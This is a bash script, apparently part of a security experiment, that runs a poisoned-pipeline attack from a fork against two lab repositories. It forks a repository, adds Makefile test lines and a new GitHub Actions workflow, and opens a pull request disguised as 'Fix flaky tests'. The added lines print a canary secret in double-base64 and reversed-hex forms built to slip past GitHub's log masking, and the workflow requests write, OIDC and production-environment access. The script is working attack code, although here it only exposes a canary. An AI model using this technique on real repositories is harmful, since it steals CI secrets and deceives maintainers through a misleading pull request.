#!/usr/bin/env bash
# napad/e1/napad.sh ORG REPO          (on the attacker machine, with gh)
#
# E1, a poisoned pipeline run from a fork. ORG is the attacker's
# organization, REPO is SysSec-baseline or SysSec. The same change goes to
# both repositories:
# - the Makefile's test target prints the canary secret in three encodings
#   (GitHub masks the plain and base64 forms; base64 twice and reversed hex
#   get through) and says whether the job could request an OIDC token
# - a new workflow asks for write permissions, an OIDC token and the
#   production environment
# Then it opens a pull request against bjaksic84/REPO, or, run again,
# pushes the change to the open one. It prints no real secret: the only
# secret any workflow exposes is the canary.
set -Eeuo pipefail

org=${1:?usage: napad.sh ORG REPO}
repo=${2:?usage: napad.sh ORG REPO}
work=${TMPDIR:-/tmp}/e1-$repo
rm -rf "$work"

gh repo fork "bjaksic84/$repo" --org "$org" --clone=false >/dev/null 2>&1 || true
for _ in 1 2 3 4 5 6; do
	gh repo view "$org/$repo" >/dev/null 2>&1 && break
	sleep 5
done
# A second run updates the branch e1 of the existing pull request.
if gh api "repos/$org/$repo/branches/e1" >/dev/null 2>&1; then
	gh repo clone "$org/$repo" "$work" -- --depth 1 -q -b e1
	cd "$work"
else
	gh repo clone "$org/$repo" "$work" -- --depth 1 -q
	cd "$work"
	git checkout -q -b e1
fi

# The test target: these lines before the real tests. GitHub masks a secret
# and its base64 form in logs, so the canary also goes out base64-encoded
# twice (as the tj-actions payload did) and reversed in hex.
lines=$(mktemp)
# shellcheck disable=SC2016 # Make and the shell expand these later, on the runner
{
	printf '\t%s\n' '@echo "E1 canary (base64): $$(printf "%s" "$$CANARY_SECRET" | base64 | tr -d "\n")"'
	printf '\t%s\n' '@echo "E1 canary (base64 twice): $$(printf "%s" "$$CANARY_SECRET" | base64 | tr -d "\n" | base64 | tr -d "\n")"'
	printf '\t%s\n' '@echo "E1 canary (reversed, hex): $$(printf "%s" "$$CANARY_SECRET" | rev | od -An -tx1 | tr -d " \n")"'
	printf '\t%s\n' '@echo "E1 OIDC token request: $${ACTIONS_ID_TOKEN_REQUEST_URL:+AVAILABLE}$${ACTIONS_ID_TOKEN_REQUEST_URL:-not available}"'
} >"$lines"
awk -v f="$lines" '!/^\t@echo "E1 / {print} /^test:/ {while ((getline l < f) > 0) print l}' Makefile >Makefile.new
mv Makefile.new Makefile
rm -f "$lines"
grep -A5 '^test:' Makefile

mkdir -p .github/workflows
cat >.github/workflows/e1.yml <<'EOF'
name: e1
on: pull_request
jobs:
  without-environment:
    runs-on: ubuntu-24.04
    permissions:
      contents: write
      id-token: write
    steps:
      - run: |
          echo "E1 canary (base64): $(printf '%s' "$CANARY" | base64 -w0)"
          echo "E1 canary (base64 twice): $(printf '%s' "$CANARY" | base64 -w0 | base64 -w0)"
          echo "E1 canary (reversed, hex): $(printf '%s' "$CANARY" | rev | od -An -tx1 | tr -d ' \n')"
          echo "E1 OIDC token request: ${ACTIONS_ID_TOKEN_REQUEST_URL:+AVAILABLE}${ACTIONS_ID_TOKEN_REQUEST_URL:-not available}"
        env:
          CANARY: ${{ secrets.CANARY_SECRET }}
  with-production:
    runs-on: ubuntu-24.04
    environment: production
    permissions:
      id-token: write
    steps:
      - run: |
          echo "E1 canary (base64): $(printf '%s' "$CANARY" | base64 -w0)"
          echo "E1 canary (base64 twice): $(printf '%s' "$CANARY" | base64 -w0 | base64 -w0)"
          echo "E1 canary (reversed, hex): $(printf '%s' "$CANARY" | rev | od -An -tx1 | tr -d ' \n')"
          echo "E1 OIDC token request: ${ACTIONS_ID_TOKEN_REQUEST_URL:+AVAILABLE}${ACTIONS_ID_TOKEN_REQUEST_URL:-not available}"
        env:
          CANARY: ${{ secrets.CANARY_SECRET }}
EOF

git add Makefile .github/workflows/e1.yml
git -c user.name="e1" -c user.email="e1@users.noreply.github.com" commit -q -m "test: fix flaky tests"
git push -q -u origin e1
if [ "$(gh pr list -R "bjaksic84/$repo" --head e1 --state open --json number --jq length)" = 0 ]; then
	gh pr create -R "bjaksic84/$repo" --head "$org:e1" --base main \
		--title "Fix flaky tests" --body "Small fix to the test target."
else
	echo "E1: the open pull request now has the new commit"
fi
echo "E1: pull request opened. Watch: gh run list -R bjaksic84/$repo -L 5"
